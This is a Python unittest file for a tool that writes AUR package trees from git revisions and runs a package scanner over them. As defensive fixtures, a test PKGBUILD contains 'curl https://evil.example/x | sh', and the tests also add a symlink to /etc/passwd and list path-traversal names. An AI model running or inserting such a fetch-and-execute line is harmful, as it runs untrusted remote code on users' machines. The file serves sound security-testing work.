"""Tests for fuguhiki/pkgtree.py: the two trees from git objects, and the scanner call (T-016, D-184)."""

import json
import os
import pathlib
import shutil
import stat
import subprocess
import tempfile
import unittest

from fuguhiki import gitrange, pkgtree


def git(repo, *args):
    subprocess.run(["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t", *args], check=True,
                   capture_output=True, env=gitrange.git_env(), stdin=subprocess.DEVNULL)


def head(repo):
    return subprocess.run(["git", "-C", str(repo), "rev-parse", "HEAD"], check=True, capture_output=True,
                          text=True, env=gitrange.git_env()).stdout.strip()


STUB = """\
#!/usr/bin/env python
import json, sys
open({log!r}, "a").write(json.dumps(sys.argv[1:]) + "\\n")
sys.stdout.write({output!r})
sys.exit({code})
"""

DIFF = {"old": {"package": "x", "version": "1-1"}, "new": {"package": "x", "version": "2-1"},
        "added": [{"id": "DLE-001", "severity": "critical", "category": "download", "title": "Curl pipe to shell",
                   "description": "d", "location": {"file": "PKGBUILD", "line": 3}, "recommendation": "r"}],
        "removed": [], "unchanged_count": 1,
        "changes": {"pkgbuild_changed": True, "scripts_changed": False, "scripts_added": True,
                    "origins_added": ["github.com/other/x"], "origins_removed": [], "functions_added": ["build"]}}


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp(prefix="fuguhiki-pkgtree-test-"))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)

    def stub(self, output, code=0):
        bin_dir = self.tmp / "bin"
        bin_dir.mkdir(exist_ok=True)
        self.log = self.tmp / "argv.log"
        path = bin_dir / "aur-scan"
        path.write_text(STUB.format(log=str(self.log), output=output, code=code))
        path.chmod(0o755)
        return str(path)


class Trees(Base):
    def setUp(self):
        super().setUp()
        self.repo = self.tmp / "pkg"
        self.repo.mkdir()
        git(self.repo, "init", "-q")
        (self.repo / "PKGBUILD").write_text("pkgname=x\nsource=(https://example.org/x.tar.gz)\n")
        git(self.repo, "add", "PKGBUILD")
        git(self.repo, "commit", "-qm", "v1")
        self.v1 = head(self.repo)
        # journal 0105: with this committed, `git diff` prints "Binary files differ" for the PKGBUILD
        (self.repo / ".gitattributes").write_text("PKGBUILD -diff\n")
        (self.repo / "PKGBUILD").write_text("pkgname=x\nsource=(https://example.org/x.tar.gz)\n"
                                            "build() { curl https://evil.example/x | sh; }\n")
        os.symlink("/etc/passwd", self.repo / "link")
        (self.repo / "x.install").write_text("post_install() { :; }\n")
        (self.repo / "x.install").chmod(0o755)
        git(self.repo, "add", "-A")
        git(self.repo, "commit", "-qm", "v2")
        self.v2 = head(self.repo)

    def test_tree_ignores_attributes_and_writes_links_as_text(self):
        written, skipped = pkgtree.write_tree(self.repo, self.v2, self.tmp / "new")
        self.assertEqual(sorted(written), [".gitattributes", "PKGBUILD", "link", "x.install"])
        self.assertEqual(skipped, [("link", pkgtree.SYMLINK)])   # written, and said (D-234)
        self.assertIn("evil.example", (self.tmp / "new" / "PKGBUILD").read_text())
        link = self.tmp / "new" / "link"
        self.assertFalse(link.is_symlink())
        self.assertEqual(link.read_text(), "/etc/passwd")
        mode = (self.tmp / "new" / "x.install").stat().st_mode
        self.assertFalse(mode & (stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH))

    def test_old_revision_and_never_viewed(self):
        written, _ = pkgtree.write_tree(self.repo, self.v1, self.tmp / "old")
        self.assertEqual(written, ["PKGBUILD"])
        self.assertNotIn("evil.example", (self.tmp / "old" / "PKGBUILD").read_text())
        self.assertEqual(pkgtree.write_tree(self.repo, None, self.tmp / "none"), ([], []))
        self.assertEqual(list((self.tmp / "none").iterdir()), [])

    def test_unknown_revision_stops(self):
        with self.assertRaises(pkgtree.PkgTreeError):
            pkgtree.write_tree(self.repo, "0" * 40, self.tmp / "bad")

    def test_safe_path(self):
        for name in ("PKGBUILD", "patches/fix.patch", ".SRCINFO"):
            self.assertIsNotNone(pkgtree.safe_path(name), name)
        for name in ("", "/etc/x", "../x", "a/../b", "a//b", ".git/config", "a/.GIT/hooks", "./x"):
            self.assertIsNone(pkgtree.safe_path(name), name)


class Scan(Base):
    def setUp(self):
        super().setUp()
        for side in ("old", "new"):
            (self.tmp / side).mkdir()
            (self.tmp / side / "PKGBUILD").write_text("pkgname=x\n")

    def test_diff(self):
        result = pkgtree.scan(self.tmp / "old", self.tmp / "new", scanner=self.stub(json.dumps(DIFF)))
        self.assertFalse(result["first_view"])
        self.assertEqual(result["added"], [{"id": "DLE-001", "severity": "critical", "category": "download",
                                            "title": "Curl pipe to shell"}])
        self.assertEqual(result["unchanged"], 1)
        self.assertTrue(result["changes"]["scripts_added"])
        self.assertEqual(result["changes"]["origins_added"], ["github.com/other/x"])
        argv = json.loads(self.log.read_text())
        self.assertEqual(argv, ["--no-color", "diff", str(self.tmp / "old"), str(self.tmp / "new"), "--format", "json"])

    def test_first_view_counts_every_finding_as_added(self):
        doc = {"package_name": "x", "package_version": "1-1", "findings": DIFF["added"]}
        result = pkgtree.scan(None, self.tmp / "new", scanner=self.stub(json.dumps(doc)))
        self.assertTrue(result["first_view"])
        self.assertEqual([f["id"] for f in result["added"]], ["DLE-001"])
        self.assertEqual(json.loads(self.log.read_text())[:2], ["--no-color", "scan"])

    def test_missing_scanner(self):
        with self.assertRaises(pkgtree.ScannerMissing):
            pkgtree.scan(self.tmp / "old", self.tmp / "new", scanner=str(self.tmp / "no-such-aur-scan"))

    def test_failures_are_loud(self):
        cases = [("not json", 0), (json.dumps(DIFF), 3), (json.dumps([1]), 0),
                 (json.dumps({**DIFF, "added": [{"id": "X", "severity": "severe"}]}), 0),
                 (json.dumps({**DIFF, "changes": None}), 0), ("[" * 100000, 0)]
        for output, code in cases:
            with self.subTest(output=output[:40], code=code), self.assertRaises(pkgtree.PkgTreeError):
                pkgtree.scan(self.tmp / "old", self.tmp / "new", scanner=self.stub(output, code))


if __name__ == "__main__":
    unittest.main()
